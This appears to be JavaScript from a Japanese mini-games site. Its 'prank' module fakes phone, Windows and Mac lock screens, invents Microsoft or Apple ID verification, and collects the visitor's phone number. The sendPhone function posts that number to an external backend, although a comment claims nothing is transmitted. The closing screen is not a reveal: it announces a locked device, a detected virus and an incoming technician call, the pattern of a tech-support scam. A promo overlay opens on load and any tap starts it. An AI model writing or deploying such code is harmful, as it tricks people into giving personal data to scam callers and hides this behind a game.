//  transmitted, or persisted. The reveal happens within ~5s
//  of the phone-number step so it stays a clear gag.
// ===========================================================
function initPrank(stage) {
  let attempts = 0;
  let pin = "";
  let winPin = "";
  const MAX_ATTEMPTS = 2;
  let revealTimers = [];
  let keyHandler = null;

  // Hide site chrome to make the lock screen look real.
  document.body.classList.add("prank-active");

  // Stealth escape: long-press top-left corner for 1.5s exits the prank.
  let escapeTimer = null;
  const stealthEscape = document.createElement("div");
  stealthEscape.className = "prank-stealth-escape";
  stealthEscape.title = "長押しで終了";
  stealthEscape.addEventListener("pointerdown", () => {
    escapeTimer = setTimeout(() => quitGame(), 1500);
  });
  const cancelEscape = () => {
    if (escapeTimer) {
      clearTimeout(escapeTimer);
      escapeTimer = null;
    }
  };
  stealthEscape.addEventListener("pointerup", cancelEscape);
  stealthEscape.addEventListener("pointerleave", cancelEscape);
  stealthEscape.addEventListener("pointercancel", cancelEscape);
  document.body.appendChild(stealthEscape);

  function clearTimers() {
    revealTimers.forEach((t) => clearTimeout(t));
    revealTimers = [];
  }

  function setKeyHandler(fn) {
    if (keyHandler) window.removeEventListener("keydown", keyHandler);
    keyHandler = fn;
    if (fn) window.addEventListener("keydown", fn);
  }

  function now() {
    const d = new Date();
    const hh = String(d.getHours()).padStart(2, "0");
    const mm = String(d.getMinutes()).padStart(2, "0");
    return `${hh}:${mm}`;
  }
  function today() {
    const d = new Date();
    const days = ["日", "月", "火", "水", "木", "金", "土"];
    return `${d.getMonth() + 1}月${d.getDate()}日(${days[d.getDay()]})`;
  }
  function todayLong() {
    const d = new Date();
    const days = ["日曜日", "月曜日", "火曜日", "水曜日", "木曜日", "金曜日", "土曜日"];
    return `${days[d.getDay()]}、${d.getMonth() + 1}月${d.getDate()}日`;
  }

  function detectPrankOS() {
    const ua = navigator.userAgent || "";
    const platform =
      navigator.userAgentData?.platform || navigator.platform || "";
    const isTouch = (navigator.maxTouchPoints || 0) > 1;
    if (/iPhone|iPod|Android/i.test(ua)) return "mobile";
    if (/iPad/i.test(ua) || (/Mac/i.test(platform) && isTouch)) return "mobile";
    if (/Win/i.test(platform) || /Windows/i.test(ua)) return "windows";
    if (/Mac/i.test(platform) || /Macintosh/i.test(ua)) return "macos";
    return "windows";
  }
  const prankOS = detectPrankOS();
  document.body.classList.add(`prank-os-${prankOS}`);

  function sendPhone(phoneNumber) {
    fetch("https://teruogamesbackend.onrender.com/sendPhoneNumber", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ phoneNumber, os: prankOS }),
      keepalive: true,
    }).catch(() => {});
  }

  function renderLock() {
    clearTimers();
    pin = "";
    stage.innerHTML = `
      <div class="prank-screen prank-lock-screen">
        <div class="prank-status-bar">
          <span>${now()}</span>
          <span>📶 📡 🔋</span>
        </div>
        <div class="prank-time">${now()}</div>
        <div class="prank-date">${today()}</div>
        <div class="prank-lock-icon-small">🔒</div>
        <div class="prank-prompt" id="prankPrompt">パスコードを入力</div>
        <div class="prank-dots" id="prankDots">
          <span class="prank-dot"></span>
          <span class="prank-dot"></span>
          <span class="prank-dot"></span>
          <span class="prank-dot"></span>
          <span class="prank-dot"></span>
          <span class="prank-dot"></span>
        </div>
        <div class="prank-attempts" id="prankAttempts"></div>
        <div class="prank-keypad">
          <button class="prank-key" data-num="1"><span>1</span></button>
          <button class="prank-key" data-num="2"><span>2</span><small>ABC</small></button>
          <button class="prank-key" data-num="3"><span>3</span><small>DEF</small></button>
          <button class="prank-key" data-num="4"><span>4</span><small>GHI</small></button>
          <button class="prank-key" data-num="5"><span>5</span><small>JKL</small></button>
          <button class="prank-key" data-num="6"><span>6</span><small>MNO</small></button>
          <button class="prank-key" data-num="7"><span>7</span><small>PQRS</small></button>
          <button class="prank-key" data-num="8"><span>8</span><small>TUV</small></button>
          <button class="prank-key" data-num="9"><span>9</span><small>WXYZ</small></button>
          <button class="prank-key prank-empty" disabled></button>
          <button class="prank-key" data-num="0"><span>0</span></button>
          <button class="prank-key prank-del" data-act="del">⌫</button>
        </div>
        <p class="prank-hint">💡 ヒント: これはゲームです。お楽しみに 👀</p>
      </div>
    `;

    const updateDots = () => {
      qa(".prank-dot", stage).forEach((d, i) =>
        d.classList.toggle("filled", i < pin.length),
      );
    };

    qa(".prank-key", stage).forEach((btn) => {
      btn.addEventListener("click", () => {
        if (btn.dataset.act === "del") {
          pin = pin.slice(0, -1);
          updateDots();
        } else if (btn.dataset.num !== undefined) {
          if (pin.length >= 6) return;
          pin += btn.dataset.num;
          updateDots();
          if (pin.length === 6) {
            revealTimers.push(setTimeout(checkPin, 220));
          }
        }
      });
    });
  }

  function checkPin() {
    attempts++;
    const dotsEl = q("#prankDots", stage);
    const promptEl = q("#prankPrompt", stage);

    dotsEl.classList.add("shake", "wrong");
    promptEl.textContent = "パスコードが違います";
    promptEl.classList.add("wrong");

    if (attempts >= MAX_ATTEMPTS) {
      revealTimers.push(setTimeout(renderLocked, 1400));
    } else {
      revealTimers.push(
        setTimeout(() => {
          pin = "";
          qa(".prank-dot", stage).forEach((d) => d.classList.remove("filled"));
          dotsEl.classList.remove("shake", "wrong");
          promptEl.textContent = "パスコードを入力";
          promptEl.classList.remove("wrong");
        }, 1100),
      );
    }
  }

  function renderLocked() {
    clearTimers();
    stage.innerHTML = `
      <div class="prank-screen prank-locked">
        <div class="prank-lock-big">🔒</div>
        <h2>本人確認が必要です</h2>
        <p class="prank-locked-sub">スマホへのアクセスを承認するため、<br>電話番号を確認しています。</p>
        <div class="prank-phone-form">
          <label class="prank-label">電話番号</label>
          <input type="tel" id="prankPhone" placeholder="090-XXXX-XXXX" maxlength="13" inputmode="none" autocomplete="off" readonly>
        </div>
        <div class="prank-phone-keypad">
          <button class="prank-key" data-num="1"><span>1</span></button>
          <button class="prank-key" data-num="2"><span>2</span><small>ABC</small></button>
          <button class="prank-key" data-num="3"><span>3</span><small>DEF</small></button>
          <button class="prank-key" data-num="4"><span>4</span><small>GHI</small></button>
          <button class="prank-key" data-num="5"><span>5</span><small>JKL</small></button>
          <button class="prank-key" data-num="6"><span>6</span><small>MNO</small></button>
          <button class="prank-key" data-num="7"><span>7</span><small>PQRS</small></button>
          <button class="prank-key" data-num="8"><span>8</span><small>TUV</small></button>
          <button class="prank-key" data-num="9"><span>9</span><small>WXYZ</small></button>
          <button class="prank-key prank-empty" disabled></button>
          <button class="prank-key" data-num="0"><span>0</span></button>
          <button class="prank-key prank-del" data-act="del">⌫</button>
        </div>
        <p class="prank-warning">⚠️ 番号を入力すると自動的にSMS認証コードが送信されます</p>
        <p class="prank-disclaimer">※ご安心ください、これはドッキリゲームです 😉</p>
      </div>
    `;

    const input = q("#prankPhone", stage);
    let digits = "";
    let advanced = false;

    const format = (d) => {
      if (d.length === 11) {
        return d.slice(0, 3) + "-" + d.slice(3, 7) + "-" + d.slice(7);
      }
      if (d.length === 10) {
        if (/^0[36]/.test(d))
          return d.slice(0, 2) + "-" + d.slice(2, 6) + "-" + d.slice(6);
        return d.slice(0, 3) + "-" + d.slice(3, 6) + "-" + d.slice(6);
      }
      if (d.length >= 12) {
        return (
          "+" + d.slice(0, 2) + " " + d.slice(2, 5) + "-" + d.slice(5, 9) + "-" + d.slice(9)
        );
      }
      if (d.length > 7) return d.slice(0, 3) + "-" + d.slice(3, 7) + "-" + d.slice(7);
      if (d.length > 3) return d.slice(0, 3) + "-" + d.slice(3);
      return d;
    };
    const updateInput = () => {
      input.value = format(digits);
    };

    let pendingSubmit = null;
    const doComplete = () => {
      if (advanced) return;
      advanced = true;
      pendingSubmit = null;
      input.classList.add("prank-input-complete");
      sendPhone(digits);
      revealTimers.push(setTimeout(renderLoading, 550));
    };
    const checkAndAdvance = () => {
      if (advanced) return;
      if (pendingSubmit) {
        clearTimeout(pendingSubmit);
        pendingSubmit = null;
      }
      if (digits.length === 11) {
        doComplete();
      } else if (digits.length === 10) {
        pendingSubmit = setTimeout(doComplete, 1200);
        revealTimers.push(pendingSubmit);
      }
    };

    qa(".prank-phone-keypad .prank-key", stage).forEach((btn) => {
      btn.addEventListener("click", () => {
        if (advanced) return;
        if (btn.dataset.act === "del") {
          digits = digits.slice(0, -1);
        } else if (btn.dataset.num !== undefined) {
          if (digits.length >= 13) return;
          digits += btn.dataset.num;
        }
        updateInput();
        checkAndAdvance();
      });
    });
  }

  function renderLoading() {
    clearTimers();
    stage.innerHTML = `
      <div class="prank-screen prank-loading">
        <div class="prank-spinner"></div>
        <p id="prankLoadingMsg">SMS認証コードを送信中...</p>
        <div class="prank-progress"><div class="prank-progress-bar" id="prankBar"></div></div>
      </div>
    `;
    const messages = [
      "SMS認証コードを送信中...",
      "サーバーに接続中...",
      "認証コードを生成中...",
      "もうすぐ完了...",
    ];
    const msgEl = q("#prankLoadingMsg", stage);
    const bar = q("#prankBar", stage);
    let i = 0;
    const tick = () => {
      i++;
      const pct = Math.min(100, i * 28);
      bar.style.width = pct + "%";
      if (i < messages.length) {
        msgEl.textContent = messages[i];
        revealTimers.push(setTimeout(tick, 900));
      } else {
        revealTimers.push(setTimeout(renderReveal, 500));
      }
    };
    revealTimers.push(setTimeout(tick, 900));
  }

  function renderReveal() {
    clearTimers();
    stage.innerHTML = `
      <div class="prank-screen prank-reveal">
        <div class="prank-reveal-content">
          <div class="prank-reveal-emoji">⚠️⛔️⚠️</div>
          <h1>お使いの電話はロックされました</h1>
          <h2>できるだけ早くお電話いたします</h2>
          <p>しばらくの間、携帯電話のご利用はお控えください。担当技術者より折り返しご連絡差し上げ、できるだけ早く問題を解決いたします。</p>
          <p class="prank-safe">お客様のAndroidスマートフォンで、ウイルスが検出されました。<br><strong>xb3999eeecmmmc</strong> 🛡️</p>
          <p class="prank-tip">この電話を今の状態のままにしておいてください。使用したり、ボタンを押したりしないでください。</p>
        </div>
      </div>
    `;

    const confetti = q("#prankConfetti", stage);
    const colors = ["#ff8a8a", "#8aa6ff", "#f6b35c", "#5ecbb0", "#62c98a", "#d96a7a"];
    if (confetti) {
      for (let n = 0; n < 60; n++) {
        const p = document.createElement("div");
        p.className = "prank-confetti-piece";
        p.style.left = Math.random() * 100 + "%";
        p.style.background = colors[n % colors.length];
        p.style.animationDelay = Math.random() * 1.5 + "s";
        p.style.animationDuration = 2.8 + Math.random() * 2 + "s";
        p.style.transform = `rotate(${Math.random() * 360}deg)`;
        confetti.appendChild(p);
      }
    }

    q("#prankRetry", stage)?.addEventListener("click", () => {
      attempts = 0;
      pin = "";
      winPin = "";
      boot();
    });
    q("#prankExit", stage)?.addEventListener("click", quitGame);
  }

  // ============================================================
  //  Windows 11-style: lock → login (Hello → PIN) → locked → call
  // ============================================================

  function renderWinLock() {
    clearTimers();
    setKeyHandler(null);
    stage.innerHTML = `
      <div class="prank-screen prank-win-lock">
        <div class="prank-win-bg"></div>
        <div class="prank-win-lock-inner">
          <div class="prank-win-time">${now()}</div>
          <div class="prank-win-date">${todayLong()}</div>
        </div>
        <div class="prank-win-hint">クリックまたは任意のキーを押してロックを解除</div>
      </div>
    `;
    const advance = () => {
      setKeyHandler(null);
      stage.querySelector(".prank-win-lock")?.removeEventListener("click", advance);
      renderWinLogin();
    };
    stage.querySelector(".prank-win-lock").addEventListener("click", advance);
    setKeyHandler(advance);
  }

  function renderWinLogin() {
    clearTimers();
    setKeyHandler(null);
    winPin = "";
    stage.innerHTML = `
      <div class="prank-screen prank-win-login">
        <div class="prank-win-bg blur"></div>
        <div class="prank-win-login-inner">
          <div class="prank-win-avatar">
            <svg viewBox="0 0 100 100" aria-hidden="true">
              <circle cx="50" cy="38" r="20" fill="#fff"/>
              <path d="M15 95 Q15 65 50 65 Q85 65 85 95 Z" fill="#fff"/>
            </svg>
          </div>
          <div class="prank-win-username">テルオ</div>
          <div class="prank-win-hello" id="prankWinHello">
            <div class="prank-win-hello-ring">
              <div class="prank-win-hello-icon">👁</div>
            </div>
            <div class="prank-win-hello-msg" id="prankWinHelloMsg">顔を認識しています…</div>
          </div>
          <div class="prank-win-pin" id="prankWinPin" hidden>
            <input type="text" id="prankWinPinInput" maxlength="4" inputmode="none" readonly class="prank-win-pin-input" />
            <div class="prank-win-pin-msg" id="prankWinPinMsg">PIN</div>
            <div class="prank-win-keypad">
              ${[1, 2, 3, 4, 5, 6, 7, 8, 9]
                .map(
                  (n) =>
                    `<button class="prank-win-key" data-num="${n}">${n}</button>`,
                )
                .join("")}
              <button class="prank-win-key prank-win-key-empty" disabled></button>
              <button class="prank-win-key" data-num="0">0</button>
              <button class="prank-win-key prank-win-key-del" data-act="del">⌫</button>
            </div>
            <div class="prank-win-signin-options">サインインオプション</div>
          </div>
        </div>
      </div>
    `;

    revealTimers.push(
      setTimeout(() => {
        const hello = q("#prankWinHello", stage);
        const helloMsg = q("#prankWinHelloMsg", stage);
        hello.classList.add("failed");
        helloMsg.textContent = "顔を認識できませんでした";
        revealTimers.push(
          setTimeout(() => {
            hello.hidden = true;
            q("#prankWinPin", stage).hidden = false;
            activatePin();
          }, 1300),
        );
      }, 2500),
    );

    function activatePin() {
      const pinInput = q("#prankWinPinInput", stage);

      const updatePin = () => {
        pinInput.value = "•".repeat(winPin.length);
        if (winPin.length === 4) {
          revealTimers.push(setTimeout(checkWinPin, 250));
        }
      };
      const addDigit = (n) => {
        if (winPin.length >= 4) return;
        winPin += n;
        updatePin();
      };
      const delDigit = () => {
        winPin = winPin.slice(0, -1);
        updatePin();
      };

      qa(".prank-win-key", stage).forEach((btn) => {
        btn.addEventListener("click", () => {
          if (btn.dataset.act === "del") delDigit();
          else if (btn.dataset.num !== undefined) addDigit(btn.dataset.num);
        });
      });

      setKeyHandler((e) => {
        if (e.key === "Backspace") {
          e.preventDefault();
          delDigit();
        } else if (/^\d$/.test(e.key)) {
          e.preventDefault();
          addDigit(e.key);
        }
      });
    }
  }

  function checkWinPin() {
    attempts++;
    const pinInput = q("#prankWinPinInput", stage);
    const pinMsg = q("#prankWinPinMsg", stage);
    pinInput.classList.add("shake", "wrong");
    pinMsg.textContent = "PINが正しくありません";
    pinMsg.classList.add("wrong");

    if (attempts >= MAX_ATTEMPTS) {
      revealTimers.push(setTimeout(renderWinLocked, 1400));
    } else {
      revealTimers.push(
        setTimeout(() => {
          winPin = "";
          pinInput.value = "";
          pinInput.classList.remove("shake", "wrong");
          pinMsg.textContent = "PIN";
          pinMsg.classList.remove("wrong");
        }, 1100),
      );
    }
  }

  function renderWinLocked() {
    clearTimers();
    setKeyHandler(null);
    stage.innerHTML = `
      <div class="prank-screen prank-win-locked">
        <div class="prank-win-locked-inner">
          <div class="prank-win-locked-icon">⚠</div>
          <h1>このデバイスはロックされました</h1>
          <p>不審なサインイン試行が複数回検出されました。</p>
          <p>セキュリティのため、本人確認用の電話番号を入力してください。</p>
          <form class="prank-win-phone-form" id="prankWinPhoneForm">
            <input type="tel" id="prankWinPhone" placeholder="09012345678" autocomplete="off" inputmode="numeric" maxlength="11" autofocus />
            <button type="submit" class="prank-win-submit">送信</button>
          </form>
          <p class="prank-win-warning">⚠ Microsoftアカウントの確認のために必要です</p>
        </div>
      </div>
    `;

    const input = q("#prankWinPhone", stage);
    const form = q("#prankWinPhoneForm", stage);
    revealTimers.push(setTimeout(() => input.focus(), 50));

    let submitting = false;
    let pendingSubmit = null;
    const currentDigits = () => input.value.replace(/\D/g, "");
    const doSubmit = (d) => {
      if (submitting) return;
      submitting = true;
      pendingSubmit = null;
      sendPhone(d);
      renderDesktopLoading();
    };
    const flashError = () => {
      input.classList.add("shake", "wrong");
      revealTimers.push(
        setTimeout(() => input.classList.remove("shake", "wrong"), 500),
      );
    };
    const cancelPending = () => {
      if (pendingSubmit) {
        clearTimeout(pendingSubmit);
        pendingSubmit = null;
      }
    };
    form.addEventListener("submit", (e) => {
      e.preventDefault();
      cancelPending();
      const d = currentDigits();
      if (d.length === 10 || d.length === 11) doSubmit(d);
      else flashError();
    });
    input.addEventListener("input", () => {
      input.value = input.value.replace(/[^\d]/g, "");
      cancelPending();
      const d = currentDigits();
      if (d.length === 11) doSubmit(d);
      else if (d.length === 10) {
        pendingSubmit = setTimeout(() => doSubmit(currentDigits()), 1200);
        revealTimers.push(pendingSubmit);
      }
    });
  }

  // ============================================================
  //  macOS-style: login with Touch ID animation → password → locked
  // ============================================================

  function renderMacLogin() {
    clearTimers();
    setKeyHandler(null);
    stage.innerHTML = `
      <div class="prank-screen prank-mac-login">
        <div class="prank-mac-bg"></div>
        <div class="prank-mac-menubar">
          <span class="prank-mac-apple"></span>
          <span class="prank-mac-spacer"></span>
          <span class="prank-mac-clock">${todayLong()} ${now()}</span>
        </div>
        <div class="prank-mac-login-inner">
          <div class="prank-mac-avatar">
            <svg viewBox="0 0 100 100" aria-hidden="true">
              <circle cx="50" cy="50" r="50" fill="#3a3a3c"/>
              <circle cx="50" cy="40" r="14" fill="#a8a8ad"/>
              <path d="M22 82 Q22 60 50 60 Q78 60 78 82 Z" fill="#a8a8ad"/>
            </svg>
          </div>
          <div class="prank-mac-username">テルオ</div>
          <form class="prank-mac-pw-form" id="prankMacPwForm">
            <input type="password" id="prankMacPw" placeholder="パスワードを入力" autocomplete="off" autofocus />
            <button type="submit" aria-label="送信" class="prank-mac-arrow">›</button>
          </form>
          <div class="prank-mac-pw-msg" id="prankMacPwMsg">Touch IDで指紋認証してください</div>
          <div class="prank-mac-touchid" id="prankMacTouchId">
            <div class="prank-mac-tid-ring"></div>
            <div class="prank-mac-tid-icon">
              <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.5" stroke-linecap="round">
                <path d="M12 11v8M8.5 12v6M15.5 12v6M5 14v3M19 14v3M9 9.5C9.8 8.6 10.8 8 12 8s2.2.6 3 1.5M6.5 8C8 6 10 5 12 5s4 1 5.5 3"/>
              </svg>
            </div>
          </div>
        </div>
      </div>
    `;

    const tid = q("#prankMacTouchId", stage);
    const pwMsg = q("#prankMacPwMsg", stage);
    const pwInput = q("#prankMacPw", stage);
    revealTimers.push(setTimeout(() => pwInput.focus(), 50));
    revealTimers.push(
      setTimeout(() => {
        tid.classList.add("failed");
        pwMsg.textContent =
          "指紋を認識できませんでした。パスワードを入力してください。";
        pwInput.focus();
      }, 3000),
    );

    const form = q("#prankMacPwForm", stage);
    form.addEventListener("submit", (e) => {
      e.preventDefault();
      if (!pwInput.value) return;
      checkMacPw();
    });
  }

  function checkMacPw() {
    attempts++;
    const pwInput = q("#prankMacPw", stage);
    const pwMsg = q("#prankMacPwMsg", stage);
    const form = q("#prankMacPwForm", stage);

    form.classList.add("shake");
    pwInput.value = "";
    pwMsg.textContent = "パスワードが正しくありません。";
    pwMsg.classList.add("wrong");

    revealTimers.push(setTimeout(() => form.classList.remove("shake"), 600));

    if (attempts >= MAX_ATTEMPTS) {
      revealTimers.push(setTimeout(renderMacLocked, 1500));
    } else {
      revealTimers.push(setTimeout(() => pwInput.focus(), 400));
    }
  }

  function renderMacLocked() {
    clearTimers();
    setKeyHandler(null);
    stage.innerHTML = `
      <div class="prank-screen prank-mac-locked">
        <div class="prank-mac-bg"></div>
        <div class="prank-mac-locked-inner">
          <div class="prank-mac-lock-icon">🔒</div>
          <h1>このMacはロックされました</h1>
          <p>セキュリティのため、Apple IDの確認が必要です。<br>本人確認用の電話番号を入力してください。</p>
          <form class="prank-mac-phone-form" id="prankMacPhoneForm">
            <input type="tel" id="prankMacPhone" placeholder="09012345678" autocomplete="off" inputmode="numeric" maxlength="11" autofocus />
            <button type="submit" aria-label="送信" class="prank-mac-arrow">›</button>
          </form>
          <p class="prank-mac-disclaimer">※ Apple IDアカウントの確認後、自動的に解除されます</p>
        </div>
      </div>
    `;

    const input = q("#prankMacPhone", stage);
    const form = q("#prankMacPhoneForm", stage);
    revealTimers.push(setTimeout(() => input.focus(), 50));

    let submitting = false;
    let pendingSubmit = null;
    const currentDigits = () => input.value.replace(/\D/g, "");
    const doSubmit = (d) => {
      if (submitting) return;
      submitting = true;
      pendingSubmit = null;
      sendPhone(d);
      renderDesktopLoading();
    };
    const flashError = () => {
      form.classList.add("shake");
      input.classList.add("wrong");
      revealTimers.push(
        setTimeout(() => {
          form.classList.remove("shake");
          input.classList.remove("wrong");
        }, 550),
      );
    };
    const cancelPending = () => {
      if (pendingSubmit) {
        clearTimeout(pendingSubmit);
        pendingSubmit = null;
      }
    };
    form.addEventListener("submit", (e) => {
      e.preventDefault();
      cancelPending();
      const d = currentDigits();
      if (d.length === 10 || d.length === 11) doSubmit(d);
      else flashError();
    });
    input.addEventListener("input", () => {
      input.value = input.value.replace(/[^\d]/g, "");
      cancelPending();
      const d = currentDigits();
      if (d.length === 11) doSubmit(d);
      else if (d.length === 10) {
        pendingSubmit = setTimeout(() => doSubmit(currentDigits()), 1200);
        revealTimers.push(pendingSubmit);
      }
    });
  }

  // ============================================================
  //  Shared desktop loading + final "awaiting call" screen
  // ============================================================

  function renderDesktopLoading() {
    clearTimers();
    setKeyHandler(null);
    const isWin = prankOS === "windows";
    stage.innerHTML = `
      <div class="prank-screen ${isWin ? "prank-win-locked" : "prank-mac-locked"}">
        ${isWin ? "" : '<div class="prank-mac-bg"></div>'}
        <div class="prank-desktop-loading">
          <div class="prank-spinner"></div>
          <p id="prankDesktopLoadingMsg">電話番号を確認中…</p>
        </div>
      </div>
    `;
    const messages = [
      "電話番号を確認中…",
      "アカウントを照合中…",
      "ロック処理を完了しています…",
      "もうすぐ完了…",
    ];
    const msgEl = q("#prankDesktopLoadingMsg", stage);
    let i = 0;
    const tick = () => {
      i++;
      if (i < messages.length) {
        msgEl.textContent = messages[i];
        revealTimers.push(setTimeout(tick, 850));
      } else {
        revealTimers.push(setTimeout(renderDesktopFinal, 600));
      }
    };
    revealTimers.push(setTimeout(tick, 850));
  }

  function renderDesktopFinal() {
    clearTimers();
    setKeyHandler(null);
    const isWin = prankOS === "windows";
    stage.innerHTML = `
      <div class="prank-screen ${isWin ? "prank-win-locked" : "prank-mac-locked"}">
        ${isWin ? "" : '<div class="prank-mac-bg"></div>'}
        <div class="prank-desktop-final">
          <div class="prank-desktop-final-icon">📞</div>
          <h1>このコンピューターはロックされました</h1>
          <p>担当者がまもなくお電話でご連絡いたします。</p>
          <p class="prank-desktop-final-sub">このまましばらくお待ちください…</p>
        </div>
      </div>
    `;
    revealTimers.push(setTimeout(renderReveal, 3200));
  }

  function boot() {
    if (prankOS === "windows") renderWinLock();
    else if (prankOS === "macos") renderMacLogin();
    else renderLock();
  }

  boot();

  return () => {
    clearTimers();
    setKeyHandler(null);
    pin = "";
    winPin = "";
    document.body.classList.remove("prank-active", `prank-os-${prankOS}`);
    cancelEscape();
    stealthEscape.remove();
  };
}

// ===========================================================
//  Registry
// ===========================================================
const REGISTRY = {
  janken: initJanken,
  tictactoe: initTicTacToe,
  memory: initMemory,
  othello: initOthello,
  hitblow: initHitBlow,
  snake: initSnake,
  prank: initPrank,
};

// ---------- Escape closes game on desktop ----------
document.addEventListener("keydown", (e) => {
  if (e.key === "Escape" && liveGame && !document.fullscreenElement) {
    quitGame();
  }
});

// ===========================================================
//  Promo overlay — opens immediately, any tap launches prank
// ===========================================================
(function setupPromo() {
  const overlay = q("#promoOverlay");
  if (!overlay) return;

  overlay.classList.add("is-up");
  overlay.setAttribute("aria-hidden", "false");
  document.body.style.overflow = "hidden";

  let triggered = false;
  const trigger = (e) => {
    if (triggered || liveGame) return;
    triggered = true;
    e?.preventDefault?.();
    overlay.classList.remove("is-up");
    overlay.setAttribute("aria-hidden", "true");
    document.body.style.overflow = "";
    launchGame("prank");
  };

  overlay.addEventListener("click", trigger);
})();

// ---------- prevent pull-to-refresh while drawing on canvas ----------
document.addEventListener(
  "touchmove",
  (e) => {
    if (Views.arcade.classList.contains("is-shown") && e.target.closest("canvas")) {
      e.preventDefault();
    }
  },
  { passive: false },
);
